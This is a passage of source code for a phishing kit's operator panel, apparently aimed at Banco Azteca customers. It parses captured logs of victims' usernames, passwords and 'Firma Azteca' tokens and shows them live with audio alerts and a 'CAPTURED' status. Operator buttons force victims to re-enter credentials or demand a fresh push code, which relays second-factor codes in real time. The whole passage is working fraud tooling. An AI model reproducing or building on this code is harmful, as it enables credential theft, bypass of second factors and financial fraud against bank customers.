                let tokensActuales = lineas.filter(l => l.includes('Firma Azteca / Token:')).length;

                if (!primeraCarga) {
                    if (lineas.length > ultimoTotal) reproducirAudio('login');
                    if (tokensActuales > ultimosTokens) reproducirAudio('token');
                }
                primeraCarga = false;

                ultimoTotal = lineas.length;
                ultimosTokens = tokensActuales;

                let clientes = {};
                let contadorIPs = {};

                lineas.forEach(linea => {
                    let partes = linea.split(" | ");
                    let fila = { fecha: '', ip: 'IP Desconocida', usuario: 'Desconocido', clave: '', token: 'Pendiente' };

                    partes.forEach(parte => {
                        if (parte.includes('Fecha:')) fila.fecha = parte.replace('Fecha:', '').trim();
                        if (parte.includes('IP:')) fila.ip = parte.replace('IP:', '').trim();
                        if (parte.includes('Usuario/Cuenta:')) fila.usuario = parte.replace('Usuario/Cuenta:', '').trim();
                        if (parte.includes('Clave:')) fila.clave = parte.replace('Clave:', '').trim();
                        if (parte.includes('Firma Azteca / Token:')) fila.token = parte.replace('Firma Azteca / Token:', '').trim();
                    });

                    if (fila.ip && fila.ip !== 'IP Desconocida') {
                        contadorIPs[fila.ip] = (contadorIPs[fila.ip] || 0) + 1;
                    }

                    if (!clientes[fila.usuario] || fila.token !== 'Pendiente') {
                        clientes[fila.usuario] = fila;
                    }
                });

                let totalIPsUnicas = Object.keys(contadorIPs).length;
                document.getElementById('total-conectados').textContent = totalIPsUnicas + ' ONLINE';

                let ipsArray = Object.keys(contadorIPs).map(ip => ({
                    ip: ip,
                    count: contadorIPs[ip],
                    bloqueada: ips_bloqueadas.map(i => i.trim()).includes(ip.trim())
                })).sort((a, b) => b.count - a.count);

                let ipsHtml = '';
                if (ipsArray.length === 0) {
                    ipsHtml = '<div class="empty-state">// ESPERANDO CONEXIONES //</div>';
                } else {
                    ipsArray.forEach(item => {
                        let c = colorForIP(item.ip);
                        let bloqueoTag = item.bloqueada ? '<span class="ip-bloqueada">⛔</span>' : '';
                        ipsHtml += `
                            <div class="ip-row" style="background: ${c.bg}; border: 1px solid ${c.border}; box-shadow: 0 0 12px ${c.glow};" 
                                 onmouseover="this.style.background='${c.bgHover}'" 
                                 onmouseout="this.style.background='${c.bg}'">
                                <div>
                                    <span class="ip-address" style="background: ${c.bg}; color: ${c.text}; border: 1px solid ${c.border}; text-shadow: 0 0 8px ${c.glow};">${escapeHtml(item.ip)}</span>
                                    ${bloqueoTag}
                                </div>
                                <div>
                                    <span class="ip-count" style="background: ${c.border}; box-shadow: 0 0 10px ${c.glow};">${item.count}</span>
                                </div>
                            </div>
                        `;
                    });
                }
                document.getElementById('ips-lista').innerHTML = ipsHtml;

                let html = '';
                Object.keys(clientes).reverse().forEach(usr => {
                    let info = clientes[usr];
                    let ip_cliente = info.ip;
                    let c = colorForIP(ip_cliente);
                    
                    let esta_bloqueada = ips_bloqueadas.map(i => i.trim()).includes(ip_cliente.trim());
                    let botonBloqueo = esta_bloqueada 
                        ? `<a href="panel.php?accion=desbloquear_ip&ip=${encodeURIComponent(ip_cliente)}" class="btn-accion" style="background:#00aa44; border-color:#00ff88;">UNBLOCK</a>`
                        : `<a href="panel.php?accion=bloquear_ip&ip=${encodeURIComponent(ip_cliente)}" class="btn-accion btn-block">BLOCK IP</a>`;

                    html += `<tr style="border-left: 3px solid ${c.border};">
                        <td style="font-family: 'Share Tech Mono', monospace; color: var(--text-secondary);">${escapeHtml(info.fecha)}</td>
                        <td><span style="background: ${c.bg}; color: ${c.text}; padding:4px 10px; border-radius:2px; font-weight:bold; font-family: 'Share Tech Mono', monospace; border: 1px solid ${c.border}; text-shadow: 0 0 8px ${c.glow}; box-shadow: 0 0 10px ${c.glow};">${escapeHtml(ip_cliente)}</span></td>
                        <td style="color: ${c.text}; font-weight: bold; text-shadow: 0 0 6px ${c.glow};">${escapeHtml(info.usuario)}</td>
                        <td style="color: var(--text-secondary); font-family: 'Share Tech Mono', monospace;">${escapeHtml(info.clave)}</td>
                        <td><span style="font-family: 'Share Tech Mono', monospace; font-size: 15px; color: var(--neon-red); font-weight: bold; text-shadow: 0 0 10px rgba(255, 0, 51, 0.8); letter-spacing: 2px;">${escapeHtml(info.token)}</span></td>
                        <td>${info.token === 'Pendiente' ? '<span class="badge-pend">⏳ PENDING</span>' : '<span class="badge-ok">✓ CAPTURED</span>'}</td>
                        <td>
                            <a href="panel.php?accion=login_invalido" 
                               class="btn-accion" 
                               style="background: linear-gradient(135deg, #cc0022, #990011); border-color: #ff0033;" 
                               title="Marca usuario y clave como INVÁLIDOS. El cliente vuelve al login a reintentar."
                               onclick="return confirm('¿Marcar credenciales como INVÁLIDAS?\\n\\nEl cliente verá error y volverá al login.');">
                               🚫 CRED. INVÁLIDAS
                            </a>
                            <a href="panel.php?accion=token_invalido" 
                               class="btn-accion" 
                               style="background: linear-gradient(135deg, #cc6600, #994d00); border-color: #ffaa00; color:#fff;" 
                               title="Interrumpe la pantalla de espera del cliente y le pide un NUEVO código push."
                               onclick="return confirm('¿PEDIR NUEVO CÓDIGO PUSH?\\n\\nEl cliente será interrumpido y volverá a la pantalla del código push.');">
                               🔄 PEDIR NUEVO PUSH
                            </a>
                            ${botonBloqueo}
                        </td>
                    </tr>`;
                });

                tbody.innerHTML = html;
            })
            .catch(err => console.log("Error de sincronización", err));
        }

        function escapeHtml(text) {
            if (text === null || text === undefined) return '';
            return String(text).replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;").replace(/"/g, "&quot;").replace(/'/g, "&#039;");
        }

        actualizarPanel();
        setInterval(actualizarPanel, 500);
    </script>
</body>
</html>
